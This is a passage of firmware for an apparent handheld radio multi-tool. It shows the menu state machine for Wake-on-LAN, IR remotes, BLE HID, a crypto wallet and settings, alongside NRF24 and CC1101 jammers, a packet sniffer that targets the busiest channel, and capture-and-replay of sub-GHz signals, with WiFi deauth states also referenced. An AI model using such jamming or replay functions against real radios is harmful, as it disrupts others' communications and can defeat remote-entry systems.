            if (btnBack.shortPressFlag) { state = ST_MENU; needsRedraw = true; }
            break;

        case ST_WOL_NETWORKS:
            if (btnUp.shortPressFlag && wolNetworkCount > 0) {
                menuWolNetworks.selectedIndex = (menuWolNetworks.selectedIndex - 1 + wolNetworkCount) % wolNetworkCount;
                wolNetworkIdx = menuWolNetworks.selectedIndex;
                needsRedraw = true;
            }
            if (btnDown.shortPressFlag && wolNetworkCount > 0) {
                menuWolNetworks.selectedIndex = (menuWolNetworks.selectedIndex + 1) % wolNetworkCount;
                wolNetworkIdx = menuWolNetworks.selectedIndex;
                needsRedraw = true;
            }
            if (btnEnter.shortPressFlag && wolNetworkCount > 0) {
                if (wolConnectTo(wolNetworkIdx)) {
                    wolMenuIdx = 0;
                    menuWol.selectedIndex = 0;
                    state = ST_WOL_MENU;
                }
                else state = ST_WOL_NETWORKS;
                needsRedraw = true;
            }
            if (btnBack.shortPressFlag) { state = ST_MENU; needsRedraw = true; }
            break;

        case ST_WOL_MENU:
            if (btnUp.shortPressFlag) {
                menuWol.selectedIndex = (menuWol.selectedIndex - 1 + wolMenuCount) % wolMenuCount;
                wolMenuIdx = menuWol.selectedIndex;
                needsRedraw = true;
            }
            if (btnDown.shortPressFlag) {
                menuWol.selectedIndex = (menuWol.selectedIndex + 1) % wolMenuCount;
                wolMenuIdx = menuWol.selectedIndex;
                needsRedraw = true;
            }
            if (btnEnter.shortPressFlag) {
                if (wolMenuIdx == 0) { wolStartScan(); state = ST_WOL_SCAN; }
                else {
                    wolLoadDevices();
                    wolSavedIdx = 0;
                    menuWolSaved.selectedIndex = 0;
                    state = ST_WOL_SAVED;
                }
                needsRedraw = true;
            }
            if (btnBack.shortPressFlag) {
                wolDisconnect(); wolLoadNetworks(); wolNetworkIdx = 0;
                menuWolNetworks.selectedIndex = 0;
                state = ST_WOL_NETWORKS; needsRedraw = true;
            }
            break;

        case ST_WOL_SCAN:
            wolScanTick();
            if (btnBack.shortPressFlag || btnEnter.shortPressFlag || !wolScanning) {
                wolStopScan();
                for (int i = 0; i < wolDeviceCount; i++)
                    wolSaveFoundDevice(wolDevices[i].ip, wolDevices[i].mac);
                wolSaveDevices();
                wolDeviceIdx = 0;
                menuWolDevices.selectedIndex = 0;
                state = ST_WOL_DEVICES; needsRedraw = true;
            }
            needsRedraw = true;
            break;

case ST_WOL_DEVICES:
    if (btnUp.shortPressFlag && wolDeviceCount > 0) {
        menuWolDevices.selectedIndex = (menuWolDevices.selectedIndex - 1 + wolDeviceCount) % wolDeviceCount;
        wolDeviceIdx = menuWolDevices.selectedIndex;
        needsRedraw = true;
    }
    if (btnDown.shortPressFlag && wolDeviceCount > 0) {
        menuWolDevices.selectedIndex = (menuWolDevices.selectedIndex + 1) % wolDeviceCount;
        wolDeviceIdx = menuWolDevices.selectedIndex;
        needsRedraw = true;
    }
    if (btnEnter.shortPressFlag && wolDeviceCount > 0) {
        wolSend(wolDeviceIdx);
        u8g2.firstPage();
        do {
            u8g2.setFont(u8g2_font_9x15_t_cyrillic);
            u8g2.setCursor(10, 30); u8g2.print("Magic sent!");
        } while (u8g2.nextPage());
        delay(1200); needsRedraw = true;
    }
    if (btnEnter.longPressFlag && wolScanCurrentIp <= 254) {
        wolResumeScan(); state = ST_WOL_SCAN; needsRedraw = true;
    }
    if (btnBack.shortPressFlag) { state = ST_WOL_MENU; needsRedraw = true; }
    break;

        case ST_WOL_SAVED:
            if (btnUp.shortPressFlag && wolSavedCount > 0) {
                menuWolSaved.selectedIndex = (menuWolSaved.selectedIndex - 1 + wolSavedCount) % wolSavedCount;
                wolSavedIdx = menuWolSaved.selectedIndex;
                needsRedraw = true;
            }
            if (btnDown.shortPressFlag && wolSavedCount > 0) {
                menuWolSaved.selectedIndex = (menuWolSaved.selectedIndex + 1) % wolSavedCount;
                wolSavedIdx = menuWolSaved.selectedIndex;
                needsRedraw = true;
            }
            if (btnEnter.shortPressFlag && wolSavedCount > 0) {
                wolSendSaved(wolSavedIdx);
                u8g2.firstPage();
                do {
                    u8g2.setFont(u8g2_font_9x15_t_cyrillic);
                    u8g2.setCursor(10, 30); u8g2.print("Magic sent!");
                } while (u8g2.nextPage());
                delay(1500); needsRedraw = true;
            }
            if (btnDown.longPressFlag && wolSavedCount > 0) {
                wolDeleteSaved(wolSavedIdx);
                if (wolSavedIdx >= wolSavedCount && wolSavedCount > 0) wolSavedIdx = wolSavedCount - 1;
                needsRedraw = true;
            }
            if (btnBack.shortPressFlag) { state = ST_WOL_MENU; needsRedraw = true; }
            break;

        case ST_NRF_MENU:
            if (btnUp.shortPressFlag) {
                menuNrf.selectedIndex = (menuNrf.selectedIndex - 1 + nrfSubMenuCount) % nrfSubMenuCount;
                nrfMenuIdx = menuNrf.selectedIndex;
                needsRedraw = true;
            }
            if (btnDown.shortPressFlag) {
                menuNrf.selectedIndex = (menuNrf.selectedIndex + 1) % nrfSubMenuCount;
                nrfMenuIdx = menuNrf.selectedIndex;
                needsRedraw = true;
            }
            if (btnEnter.shortPressFlag) {
                if (nrfMenuIdx == 0) { nrfResetLevels(); state = ST_NRF_SPECTRUM; needsRedraw = false; }
                else if (nrfMenuIdx == 1) {
                    nrfSnifferReset(); nrfSnifferActive = true;
                    state = ST_NRF_SNIFFER; needsRedraw = true;
                } else if (nrfMenuIdx == 2) {
                    if (nrfJamStart(nrfJamMode)) state = ST_NRF_JAM;
                    needsRedraw = true;
                } else if (nrfMenuIdx == 3) {
                    nrfLocDensity = 0;
                    nrfLocMode = 0; // 0=scan, 1=jam
                    state = ST_NRF_LOCATOR;
                    needsRedraw = true;
                }
            }
            if (btnBack.shortPressFlag) { state = ST_MENU; needsRedraw = true; }
            nrfDrawMenu(menuNrf);
            break;

        case ST_NRF_SPECTRUM:
            if (!nrfSpectrumTick()) {
                u8g2.firstPage();
                do {
                    u8g2.setFont(u8g2_font_6x10_tf);
                    u8g2.setCursor(14, 32); u8g2.print(F("NRF24 not found"));
                } while (u8g2.nextPage());
            }
            if (btnEnter.shortPressFlag) nrfResetLevels();
            if (btnEnter.longPressFlag) { if (nrfJamStart(nrfJamMode)) state = ST_NRF_JAM; }
            if (btnBack.shortPressFlag) { nrfShutdown(); state = ST_NRF_MENU; needsRedraw = true; }
            break;

        case ST_NRF_SNIFFER: {
            static uint32_t lastSniff = 0;
            if (millis() - lastSniff > 150) {
                lastSniff = millis();
                if (!nrfSnifferTick()) {
                    u8g2.firstPage();
                    do {
                        u8g2.setFont(u8g2_font_6x10_tf);
                        u8g2.setCursor(14, 32); u8g2.print(F("NRF24 not found"));
                    } while (u8g2.nextPage());
                    break;
                }
                nrfDrawSniffer();
            }
            if (btnEnter.shortPressFlag) {
                uint8_t target = nrfSnifferBusiestCh();
                if (target != 0xFF) {
                    if (nrfJamStart(NRF_JAM_MODE_FULL)) {
                        nrfReactiveTarget = target;
                        nrfJamFixed = true;
                        nrfJamInitCW(target);
                        nrfJamChannel = target;
                        nrfSnifferActive = false;
                        state = ST_NRF_JAM; needsRedraw = true;
                    }
                }
            }
            if (btnEnter.longPressFlag) { nrfSnifferReset(); needsRedraw = true; }
            if (btnBack.shortPressFlag) { nrfSnifferActive = false; state = ST_NRF_MENU; needsRedraw = true; }
            break;
        }

        case ST_NRF_JAM: {
            nrfJamTick();

            if (btnUp.shortPressFlag) {
                uint8_t next = (nrfJamMode + 1) % NRF_JAM_MODE_COUNT;
                nrfJamSetMode(next);
                needsRedraw = true;
            }
            if (btnDown.shortPressFlag) {
                int8_t prev = (int8_t)nrfJamMode - 1;
                if (prev < 0) prev = NRF_JAM_MODE_COUNT - 1;
                nrfJamSetMode(prev);
                needsRedraw = true;
            }
            if (btnEnter.shortPressFlag) {
                nrfFhssMode = !nrfFhssMode;
                needsRedraw = true;
            }
            if (btnEnter.longPressFlag) {
                if (nrfJamActive) nrfJamStop();
                else nrfJamStart(nrfJamMode);
                needsRedraw = true;
            }
            if (btnBack.shortPressFlag) { nrfJamStop(); state = ST_NRF_MENU; needsRedraw = true; break; }

            // === BRUCE-STYLE TIGHT JAMMER LOOP ===
            // Run many hops per loop iteration for maximum speed
            for (uint8_t h = 0; h < 64 && nrfJamActive; h++) {
                nrfJamHop();
            }

            static uint32_t lastJamDraw = 0;
            if (needsRedraw || (millis() - lastJamDraw > 65)) {
                lastJamDraw = millis();
                nrfDrawJamming();
                needsRedraw = false;
            }
            break;
        }
        case ST_NRF_LOCATOR: {
            static uint32_t lastLocTick = 0;
            if (millis() - lastLocTick > 80) {
                lastLocTick = millis();
                if (!nrfLocatorTick()) {
                    u8g2.firstPage();
                    do {
                        u8g2.setFont(u8g2_font_6x10_tf);
                        u8g2.setCursor(14, 32); u8g2.print(F("NRF24 not found"));
                    } while (u8g2.nextPage());
                    break;
                }
                nrfDrawLocator();
            }
            if (nrfLocMode == 0) {
                // Режим сканирования
                if (btnUp.shortPressFlag) { nrfLocChannel = (nrfLocChannel + 1) % NRF_CHANNELS; nrfLocDensity = 0; needsRedraw = true; }
                if (btnDown.shortPressFlag) { nrfLocChannel = (nrfLocChannel + NRF_CHANNELS - 1) % NRF_CHANNELS; nrfLocDensity = 0; needsRedraw = true; }
                if (btnEnter.shortPressFlag) {
                    static const uint8_t presets[] = {2, 12, 26, 37, 62, 80};
                    static uint8_t pIdx = 0;
                    pIdx = (pIdx + 1) % 6;
                    nrfLocChannel = presets[pIdx];
                    nrfLocDensity = 0;
                    needsRedraw = true;
                }
                if (btnEnter.longPressFlag) {
                    nrfLocMode = 1; // Переключение в режим джаммера
                    nrfJamInitCW(nrfLocChannel);
                    needsRedraw = true;
                }
            } else {
                // Режим джаммера
                if (btnEnter.shortPressFlag || btnEnter.longPressFlag) {
                    nrfLocMode = 0; // Выход из режима джаммера
                    nrfJamStopCW();
                    needsRedraw = true;
                }
                if (btnUp.shortPressFlag) { nrfLocChannel = (nrfLocChannel + 1) % NRF_CHANNELS; nrfJamInitCW(nrfLocChannel); needsRedraw = true; }
                if (btnDown.shortPressFlag) { nrfLocChannel = (nrfLocChannel + NRF_CHANNELS - 1) % NRF_CHANNELS; nrfJamInitCW(nrfLocChannel); needsRedraw = true; }
            }
            if (btnBack.shortPressFlag) { 
                if (nrfLocMode == 1) nrfJamStopCW();
                nrfShutdown(); state = ST_NRF_MENU; needsRedraw = true; 
            }
            break;
        }


        // ============================================================
        // BT REMOTE — новый пункт меню (TikTok / BLE HID)
        // ============================================================
        case ST_BLE_REMOTE:
            if (btnUp.shortPressFlag)    { bleTiktokPrev();       needsRedraw = true; }
            if (btnDown.shortPressFlag)  { bleTiktokNext();       needsRedraw = true; }
            if (btnEnter.shortPressFlag) { bleTiktokDoubleTap();  needsRedraw = true; }
            if (btnEnter.longPressFlag)  { bleVolUp();            needsRedraw = true; }
            if (btnBack.shortPressFlag) {
                bleRemoteStop();
                state = ST_MENU;
                needsRedraw = true;
            }
            // Обновление статуса подключения
            {
                static bool lastConn = false;
                bool c = bleRemoteIsConnected();
                if (c != lastConn) { lastConn = c; needsRedraw = true; }
            }
            break;

        // ==================== IR REMOTE ====================
case ST_IR_MENU: {
    const int catCount = irGetCatCount();
    const char* catItems[8];
    for (int i = 0; i < catCount; i++) catItems[i] = irGetCatName(i);
    if (btnUp.shortPressFlag) {
        menuIrCats.selectedIndex = (menuIrCats.selectedIndex - 1 + catCount) % catCount;
        needsRedraw = true;
    }
    if (btnDown.shortPressFlag) {
        menuIrCats.selectedIndex = (menuIrCats.selectedIndex + 1) % catCount;
        needsRedraw = true;
    }
    irCatIdx = menuIrCats.selectedIndex;
    if (btnEnter.shortPressFlag) {
        irBrandPos = 0;
        menuIr.selectedIndex = 0;
        state = ST_IR_BRAND;
        needsRedraw = true;
    }
    if (btnBack.shortPressFlag) { state = ST_MENU; needsRedraw = true; }
    drawToolSubMenu("IR Тип", catItems, catCount, menuIrCats.selectedIndex, menuIrCats);
    break;
}
case ST_IR_BRAND: {
    const int brandCount = irGetBrandCountInCat(irCatIdx);
    const char* brandItems[16];
    for (int i = 0; i < brandCount; i++) {
        brandItems[i] = irGetBrandName(irGetBrandIdxInCat(irCatIdx, i));
    }
    if (btnUp.shortPressFlag && brandCount > 0) {
        menuIr.selectedIndex = (menuIr.selectedIndex - 1 + brandCount) % brandCount;
        needsRedraw = true;
    }
    if (btnDown.shortPressFlag && brandCount > 0) {
        menuIr.selectedIndex = (menuIr.selectedIndex + 1) % brandCount;
        needsRedraw = true;
    }
    irBrandPos = menuIr.selectedIndex;
    irBrandIdx = irGetBrandIdxInCat(irCatIdx, irBrandPos);
    if (btnEnter.shortPressFlag && brandCount > 0) {
        irCodeMenuIdx = 0;
        menuIrCodes.selectedIndex = 0;
        state = ST_IR_CODE;
        needsRedraw = true;
    }
    if (btnBack.shortPressFlag) {
        menuIrCats.selectedIndex = irCatIdx;
        state = ST_IR_MENU;
        needsRedraw = true;
    }
    drawToolSubMenu(irGetCatName(irCatIdx), brandItems, brandCount, menuIr.selectedIndex, menuIr);
    break;
}
case ST_IR_CODE: {
    int codeCount = irGetCodeCount(irBrandIdx);
    const char* codeItems[24];
    for (int i = 0; i < codeCount && i < 24; i++) codeItems[i] = irGetCodeName(irBrandIdx, i);
    if (btnUp.shortPressFlag && codeCount > 0) {
        irCodeMenuIdx = (irCodeMenuIdx - 1 + codeCount) % codeCount;
        menuIrCodes.selectedIndex = irCodeMenuIdx;
        needsRedraw = true;
    }
    if (btnDown.shortPressFlag && codeCount > 0) {
        irCodeMenuIdx = (irCodeMenuIdx + 1) % codeCount;
        menuIrCodes.selectedIndex = irCodeMenuIdx;
        needsRedraw = true;
    }
    irCodeIdx = irCodeMenuIdx;
    if (btnEnter.shortPressFlag && codeCount > 0) {
        irSendTV(irBrandIdx, irCodeIdx);
        u8g2.firstPage();
        do {
            u8g2.setFont(u8g2_font_9x15_t_cyrillic);
            u8g2.setCursor(0, 20); u8g2.print("Sent!");
            u8g2.setFont(u8g2_font_6x12_t_cyrillic);
            u8g2.setCursor(0, 40); u8g2.print(irGetCodeName(irBrandIdx, irCodeIdx));
        } while (u8g2.nextPage());
        delay(800);
        needsRedraw = true;
    }
    if (btnBack.shortPressFlag) {
        menuIr.selectedIndex = irBrandPos;
        state = ST_IR_BRAND;
        needsRedraw = true;
    }
    drawToolSubMenu(irGetBrandName(irBrandIdx), codeItems, codeCount, irCodeMenuIdx, menuIrCodes);
    break;
}

        // ==================== CC1101 ====================
        case ST_CC1101_MENU: {
            const char* ccItems[] = {"RX Capture", "Captures", "Freq Analyzer", "Spectrum", "Jammer"};
            const int ccCount = 5;
            if (btnUp.shortPressFlag) {
                menuCc1101.selectedIndex = (menuCc1101.selectedIndex - 1 + ccCount) % ccCount;
                needsRedraw = true;
            }
            if (btnDown.shortPressFlag) {
                menuCc1101.selectedIndex = (menuCc1101.selectedIndex + 1) % ccCount;
                needsRedraw = true;
            }
            if (btnEnter.shortPressFlag) {
                if (menuCc1101.selectedIndex == 0) { ccStartRX(); state = ST_CC1101_RX; }
                else if (menuCc1101.selectedIndex == 1) state = ST_CC1101_CAP;
                else if (menuCc1101.selectedIndex == 2) { ccFreqAnalyzerReset(); state = ST_CC1101_ANALYZER; }
                else if (menuCc1101.selectedIndex == 3) { ccSpectrumReset(); ccSpectrumSweep(); state = ST_CC1101_SPEC; }
                else if (menuCc1101.selectedIndex == 4) { ccJammerStart(); state = ST_CC1101_JAM; }
                needsRedraw = true;
            }
            if (btnBack.shortPressFlag) { state = ST_MENU; needsRedraw = true; }
            drawToolSubMenu("CC1101", ccItems, ccCount, menuCc1101.selectedIndex, menuCc1101);
            break;
        }
        case ST_CC1101_RX: {
            static const float rxPresets[] = {433.92f, 315.00f, 868.35f, 390.00f, 915.00f};
            static const int rxPresetCount = 5;
            ccTickRX();
            if (btnUp.shortPressFlag || btnDown.shortPressFlag) {
                int cur = 0;
                float bestDiff = 1000.0f;
                for (int i = 0; i < rxPresetCount; i++) {
                    float d = fabsf(ccFreq - rxPresets[i]);
                    if (d < bestDiff) { bestDiff = d; cur = i; }
                }
                int next = btnUp.shortPressFlag ? (cur - 1 + rxPresetCount) % rxPresetCount
                                                : (cur + 1) % rxPresetCount;
                ccSetFreq(rxPresets[next]);
                if (ccMode == CC_RX) ccStartRX();
                needsRedraw = true;
            }
            if (btnEnter.shortPressFlag) {
                if (ccMode == CC_RX) {
                    ccStrobe(0x36); ccMode = CC_IDLE;
                } else {
                    ccStartRX();
                }
                needsRedraw = true;
            }
            if (btnBack.shortPressFlag) {
                ccStrobe(0x36); ccMode = CC_IDLE;
                state = ST_CC1101_MENU; needsRedraw = true;
            }
            ccDrawRxStatus();
            break;
        }
        case ST_CC1101_JAM: {
            ccJammerHop();
            if (btnUp.shortPressFlag) { ccSetFreq(ccFreq + 1.0); needsRedraw = true; }
            if (btnDown.shortPressFlag) { ccSetFreq(ccFreq - 1.0); needsRedraw = true; }
            if (btnEnter.shortPressFlag) { ccSetPower(ccPower + 1); needsRedraw = true; }
            if (btnEnter.longPressFlag) { ccJammerStop(); state = ST_CC1101_MENU; needsRedraw = true; }
            if (btnBack.shortPressFlag) { ccJammerStop(); state = ST_CC1101_MENU; needsRedraw = true; }
            static uint32_t lastJamDraw = 0;
            if (needsRedraw || millis() - lastJamDraw > 200) { lastJamDraw = millis(); ccDrawStatus(); }
            break;
        }
        case ST_CC1101_SPEC: {
            ccSpectrumSweep();
            if (btnEnter.shortPressFlag) { ccSpectrumReset(); needsRedraw = true; }
            if (btnBack.shortPressFlag) { ccStrobe(0x36); ccMode = CC_IDLE; state = ST_CC1101_MENU; needsRedraw = true; }
            ccDrawSpectrum();
            break;
        }
        case ST_CC1101_CAP: {
            static int capIdx = 0;
            if (btnUp.shortPressFlag && ccCaptureCount > 0) { capIdx = (capIdx - 1 + ccCaptureCount) % ccCaptureCount; needsRedraw = true; }
            if (btnDown.shortPressFlag && ccCaptureCount > 0) { capIdx = (capIdx + 1) % ccCaptureCount; needsRedraw = true; }
            if (btnEnter.shortPressFlag) {
                if (ccCaptureCount > 0) {
                    CapturedPkt* p = &ccCaptures[capIdx];
                    ccSetFreq(p->freq);
                    ccSendRaw(p->data, p->len);
                    u8g2.firstPage();
                    do {
                        u8g2.setFont(u8g2_font_9x15_t_cyrillic);
                        u8g2.setCursor(0, 20); u8g2.print("Replayed!");
                    } while (u8g2.nextPage());
                    delay(600);
                }
                needsRedraw = true;
            }
            if (btnEnter.longPressFlag) {
                if (ccCaptureCount > 0) {
                    ccDeleteCapture(capIdx);
                    if (capIdx >= ccCaptureCount && ccCaptureCount > 0) capIdx = ccCaptureCount - 1;
                }
                needsRedraw = true;
            }
            if (btnBack.shortPressFlag) { state = ST_CC1101_MENU; needsRedraw = true; }
            if (ccCaptureCount > 0 && capIdx >= ccCaptureCount) capIdx = ccCaptureCount - 1;
            ccDrawCaptures(ccCaptureCount > 0 ? capIdx : -1);
            break;
        }
        case ST_CC1101_ANALYZER: {
            ccFreqAnalyzerTick();
            if (btnEnter.shortPressFlag && ccAnalyzerPeakFreq > 100.0f) {
                ccSetFreq(ccAnalyzerPeakFreq);
                u8g2.firstPage();
                do {
                    u8g2.setFont(u8g2_font_9x15_t_cyrillic);
                    u8g2.setCursor(0, 24); u8g2.printf("Tuned %.2fM", ccFreq);
                } while (u8g2.nextPage());
                delay(700);
                needsRedraw = true;
            }
            if (btnBack.shortPressFlag) { ccStrobe(0x36); ccMode = CC_IDLE; state = ST_CC1101_MENU; needsRedraw = true; }
            ccDrawFreqAnalyzer();
            break;
        }

        case ST_WALLET: {
#if defined(TON_WALLET_ENABLE) && TON_WALLET_ENABLE
            TonUiInput walletInput = {
                btnUp.shortPressFlag, btnDown.shortPressFlag,
                btnEnter.shortPressFlag, btnEnter.longPressFlag,
                btnEnter.pressed, btnEnter.pressStart,
                btnBack.shortPressFlag, btnBack.longPressFlag,
                now, &needsRedraw};
            if (ton_wallet_ui_tick(walletInput)) {
                state = ST_MENU;
                needsRedraw = true;
            }
#endif
            break;
        }

case ST_SETTINGS:
    if (btnUp.shortPressFlag) {
        if (settingsParam == 0) {
            brightness = min(255, brightness + 25);
            currentContrast = brightness; u8g2.setContrast(brightness);
        } else if (settingsParam == 1) {
            const uint32_t vals[] = {0, 10000, 15000, 30000, 60000, 120000, 300000};
            int idx = 0;
            for (int i = 0; i < 7; i++) if (vals[i] == screenTimeoutMs) { idx = i; break; }
            idx = (idx + 1) % 7;
            screenTimeoutMs = vals[idx];
        } else useCoprocessor = !useCoprocessor;
        markSettingsDirty(); needsRedraw = true;
    }
    if (btnDown.shortPressFlag) {
        if (settingsParam == 0) {
            brightness = max(0, brightness - 25);
            currentContrast = brightness; u8g2.setContrast(brightness);
        } else if (settingsParam == 1) {
            const uint32_t vals[] = {0, 10000, 15000, 30000, 60000, 120000, 300000};
            int idx = 0;
            for (int i = 0; i < 7; i++) if (vals[i] == screenTimeoutMs) { idx = i; break; }
            idx = (idx + 6) % 7;
            screenTimeoutMs = vals[idx];
        } else useCoprocessor = !useCoprocessor;
        markSettingsDirty(); needsRedraw = true;
    }
    if (btnEnter.shortPressFlag) {
        settingsParam = (settingsParam + 1) % 3;
        menuSettings.selectedIndex = settingsParam;
        needsRedraw = true;
    }
    if (btnBack.shortPressFlag) {
        if (settingsDirty) saveSettings();
        state = ST_MENU; needsRedraw = true;
    }
    break;
    }

    static AppState prevDrawState = ST_MENU;
    if (needsRedraw && screenOn) {
        bool noFade = (state == ST_GAME_SNAKE || state == ST_GAME_REACTION ||
                        state == ST_GAME_DICE || state == ST_GAME_FLAPPY ||
                        state == ST_GAME_TAMAGOCHI ||
                        state == ST_MACRO_LIST || state == ST_PIN_ENTRY ||
                        state == ST_PASSWORD_LIST || state == ST_PASSWORD_SENT ||
                        state == ST_WIFI_SCANNING || state == ST_WIFI_LIST ||
                        state == ST_WIFI_ACTION || state == ST_WIFI_DEAUTH ||
                        state == ST_WIFI_BEACON || state == ST_WIFI_PROBE ||
                        state == ST_WIFI_GRAPH_CH || state == ST_WIFI_GRAPH_TIME ||
                        state == ST_WOL_SCAN || state == ST_WOL_DEVICES ||
                        state == ST_WOL_SAVED ||
                        state == ST_NRF_MENU ||
                        state == ST_NRF_SPECTRUM ||
                        state == ST_NRF_SNIFFER ||
                        state == ST_NRF_JAM ||
                        state == ST_NRF_LOCATOR ||
                        state == ST_BLE_REMOTE ||
                        state == ST_IR_MENU ||
                        state == ST_IR_BRAND ||
                        state == ST_IR_CODE ||
                        state == ST_CC1101_MENU ||
                        state == ST_CC1101_RX ||
                        state == ST_CC1101_JAM ||
                        state == ST_CC1101_SPEC ||
                        state == ST_CC1101_CAP ||
                        state == ST_CC1101_ANALYZER ||
                        state == ST_WALLET);
        if (!noFade && state != prevDrawState) {
            fadeTo(0, 60);
            drawCurrentScreen();
            fadeTo(brightness, 120);
        } else {
            drawCurrentScreen();
        }
        prevDrawState = state;
        needsRedraw = false;
    }
    yield();
}